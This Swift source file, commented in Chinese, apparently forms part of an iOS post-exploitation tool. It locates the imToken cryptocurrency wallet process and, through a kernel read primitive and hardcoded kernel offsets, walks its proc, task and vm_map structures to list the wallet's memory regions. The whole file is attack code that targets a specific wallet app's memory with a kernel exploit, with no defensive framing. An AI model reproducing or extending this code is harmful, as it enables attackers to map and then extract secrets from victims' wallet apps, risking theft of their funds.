// HZMem — 只读：定位 imToken 进程的 task / vm_map，并读 vm_map 头部与条目
// 全部只读（krw_kreadbuf），不写任何内核/用户内存。
import Foundation

enum HZMem {

    /// 用 libproc 的 proc_listpids + proc_name 找 imToken 的 pid
    static var lastDiag = ""

    static func findPid(named needle: String) -> pid_t {
        let count = 4096
        var pids = [pid_t](repeating: 0, count: count)
        let bytes: Int32 = pids.withUnsafeMutableBufferPointer { buf in
            guard let base = buf.baseAddress else { return 0 }
            return proc_listpids(1, 0, UnsafeMutableRawPointer(base), Int32(buf.count * MemoryLayout<pid_t>.stride))
        }
        var diag = "proc_listpids bytes=\(bytes)"
        if bytes <= 0 { lastDiag = diag; return -1 }
        let n = Int(bytes) / MemoryLayout<pid_t>.stride
        diag += " n=\(n)"
        let lc = needle.lowercased()
        var named = 0
        var sample: [String] = []
        var found: pid_t = -1
        for i in 0..<n {
            let p = pids[i]
            if p <= 0 { continue }
            var nm = [CChar](repeating: 0, count: 64)
            let r = proc_name(p, &nm, 64)
            if r > 0 {
                named += 1
                let s = String(cString: nm)
                if sample.count < 10 { sample.append("\(p):\(s)") }
                let l = s.lowercased()
                if found < 0 && (l.contains(lc) || l.contains("im.token") || l.contains("im token")) { found = p }
            }
        }
        diag += " named=\(named) sample=[\(sample.joined(separator: ", "))]"
        lastDiag = diag
        return found
    }

    /// 只读：imToken pid → proc → proc_ro → task → vm_map → 头部 / 条目
    static func run(log: (String) -> Void) -> String {
        var out: [String] = []
        func emit(_ s: String) { out.append(s); log(s) }

        let pid = findPid(named: "imtoken")
        emit("HZMem: imToken pid = \(pid)")
        emit("HZMem diag: " + lastDiag)
        guard pid > 0 else { return out.joined(separator: "\n") }

        var proc: UInt64 = 0
        guard RCDemoResolveProcByPID(pid, &proc), proc != 0 else {
            emit("HZMem: RCDemoResolveProcByPID failed")
            return out.joined(separator: "\n")
        }
        emit(String(format: "HZMem: imToken proc=0x%016llx", proc))

        var roRaw: UInt64 = 0
        var e = krw_kreadbuf(proc + 0x18, &roRaw, 8)
        let procRO = e == 0 ? RCDemoPointerForAccess(roRaw) : 0
        emit(String(format: "HZMem: proc_ro=0x%016llx rc=%d", procRO, e))
        guard procRO != 0 else { return out.joined(separator: "\n") }

        var taskRaw: UInt64 = 0
        e = krw_kreadbuf(procRO + 0x8, &taskRaw, 8)
        let task = e == 0 ? RCDemoPointerForAccess(taskRaw) : 0
        emit(String(format: "HZMem: task=0x%016llx rc=%d", task, e))
        guard task != 0 else { return out.joined(separator: "\n") }

        var mapRaw: UInt64 = 0
        e = krw_kreadbuf(task + 0x28, &mapRaw, 8)
        let map = e == 0 ? RCDemoPointerForAccess(mapRaw) : 0
        emit(String(format: "HZMem: map=0x%016llx rc=%d", map, e))
        guard map != 0 else { return out.joined(separator: "\n") }

        // vm_map.hdr at map+0x10 ; hdr.links.next at hdr+0x8 ; hdr.nentries at hdr+0x20
        var hdrNext: UInt64 = 0
        var nentries: UInt32 = 0
        _ = krw_kreadbuf(map + 0x18, &hdrNext, 8)
        _ = krw_kreadbuf(map + 0x30, &nentries, 4)
        emit(String(format: "HZMem: map hdr.next=0x%016llx nentries=%u", hdrNext, nentries))

        var cur = RCDemoPointerForAccess(hdrNext)
        for i in 0..<5 {
            if cur == 0 { break }
            var start: UInt64 = 0
            var end: UInt64 = 0
            var nxt: UInt64 = 0
            _ = krw_kreadbuf(cur + 0x10, &start, 8)
            _ = krw_kreadbuf(cur + 0x18, &end, 8)
            _ = krw_kreadbuf(cur + 0x8, &nxt, 8)
            emit(String(format: "HZMem: entry[%d] @0x%016llx start=0x%016llx end=0x%016llx next=0x%016llx", i, cur, start, end, nxt))
            cur = RCDemoPointerForAccess(nxt)
        }
        return out.joined(separator: "\n")
    }
}
